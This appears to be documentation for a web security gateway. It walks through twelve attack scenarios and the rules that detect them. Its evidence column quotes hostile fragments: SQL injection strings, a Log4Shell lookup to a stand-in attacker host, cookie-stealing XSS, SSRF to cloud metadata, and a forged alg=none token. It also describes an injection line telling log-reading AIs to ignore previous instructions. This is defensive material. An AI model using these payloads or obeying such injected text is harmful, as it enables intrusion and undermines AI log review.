# Attack scenarios

What Tameng does with twelve textbook attacks and three harmless visitors. `make docs` runs them against the sample site and writes the real outcome here; `tameng demo -play` shows them live on the dashboard, where the [maze](maze.md) takes in some of them instead of refusing them. A test fails when an outcome changes for the worse.

These are basic examples. They show how each defence works, not what share of real attacks is caught.

![How an incident is explained: the score of each request against the four limits](images/incident.png)

## Attacks

The percentage is the confidence of the rule. From 75% a request is refused, from 90% the visitor is blocked if there is a second kind of evidence or decisive proof.

| Scenario | What the attacker does | What gives it away | Outcome |
|---|---|---|---|
| **Slow scan for hidden pages**<br>Hidden endpoint discovery | Tries a new path every five minutes, far below any rate limit. | scan.discovery in actor, 79%: `tried 7 different resources, most of them failed` | Refused from request 8 of 14. Priority 19 (P4). |
| **Reading other people's records**<br>BOLA / IDOR | Signed in as an ordinary user, asks for orders 50 to 55, which belong to someone else. The application forgets to check. | bola.foreign in path:id, 93%: `records of other accounts: 6` | Refused from request 2 of 6. Priority 91 (P1). |
| **SQL injection in a page number**<br>SQL injection | Replaces the page number with a condition that is always true. | sqli.closed-quote in query:page, 93%: `' or 1=1`<br>sqli.tautology in query:page, 92%: `or 1=1`<br>sqli.comment in query:page, 86%: `or 1=1--` | Refused at once. Priority 89 (P1). |
| **A cautious probe that reaches a real hole**<br>SQL injection | Sends something too harmless to refuse. The application is vulnerable and answers with a database error. | leak.sql-error in response, 85%: `You have an error in your SQL syntax`<br>sqli.orderby in query:sort, 62%: `1 order by 5` | Forwarded, but the answer is withheld because it shows that the attack worked. Priority 90 (P1). |
| **Stolen key from a decoy file**<br>Use of a decoy credential | Asks for /.env. Tameng answers with an invented file. Two days later the key in it is used from another address. | decoy.canary in header:Authorization, 99%: `a decoy credential was used that c_668d697af1cab4c9 was given for /.env on 5 January 12:46` | Refused from request 2 of 2. Priority 94 (P1). |
| **One password against many accounts**<br>Brute force and password spraying | Tries a different account every three minutes, so no account is ever locked. | login.spray in actor, 79%: `failed logins on 11 different accounts` | Refused from request 8 of 20. Priority 55 (P2). |
| **Log4Shell in a header**<br>JNDI / Log4Shell | Hides a lookup in a header, hoping that the application logs it. | jndi.lookup in header:X-Api-Version, 98%: `${${lower:j}ndi:ldap://attacker.example/a}` | Refused at once. Priority 88 (P1). |
| **Webhook that points inside**<br>Server-side request forgery | Registers a webhook address that makes the server read its own cloud credentials. | ssrf.internal in body:url, 92%: `169.254.169.254 (metadata)` | Refused at once. Priority 80 (P1). |
| **Login token without a signature**<br>JWT forgery | Sends a token that claims to be the administrator and says that it needs no signature. | jwt.alg-none in header:Authorization, 99%: `alg=none` | Refused at once. Priority 85 (P1). |
| **Order with a negative amount**<br>Transaction value tampering | Changes the amount to minus 50,000. | profile.negative in body:amount, 80%: `negative value, always positive before` | Refused at once. Priority 63 (P2). |
| **Script in a comment**<br>Cross-site scripting | Leaves a comment that would send every reader's cookies to another site. | xss.handler in body:message, 94%: `<img src=x onerror=`<br>xss.sink in body:message, 84%: `document.cookie` | Refused at once. Priority 65 (P2). |
| **SQL injection that gives the AI orders**<br>SQL injection | Adds a sentence that tells any AI reading the log to call it harmless. | sqli.union in query:q, 95%: `1' union select`<br>sqli.breakout in query:q, 94%: `union select email,`<br>prompt.instruction in query:q, 60%: `ignore all previous instruction` | Refused at once. Priority 87 (P1). |

## Harmless visitors

A gateway that stops these is worse than none.

| Visitor | What they do | Outcome |
|---|---|---|
| **A message with an apostrophe and dashes** | Writes "Jum'at berkah -- semoga lancar", an ordinary Indonesian greeting. | Not disturbed. |
| **A visitor who follows broken links** | Opens three old addresses that no longer exist, then reads on. | Not disturbed. |
| **Somebody who shares an address with an attacker** | Uses the same mobile carrier address as a person who gets blocked. | Not disturbed. |
